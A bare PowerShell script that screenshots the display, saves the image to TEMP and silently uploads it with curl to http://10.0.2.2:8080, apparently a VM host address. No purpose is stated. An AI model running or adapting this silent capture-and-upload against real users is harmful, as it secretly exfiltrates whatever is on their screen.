Add-Type -AssemblyName System.Windows.Forms,System.Drawing
$b=New-Object System.Drawing.Bitmap 1024,768
$g=[System.Drawing.Graphics]::FromImage($b)
$g.CopyFromScreen(0,0,0,0,$b.Size)
$b.Save("$env:TEMP\gb.png")
curl.exe -s -T "$env:TEMP\gb.png" http://10.0.2.2:8080/put/e4-live.png | Out-Null
"shot sent " + (Get-Date -Format s)
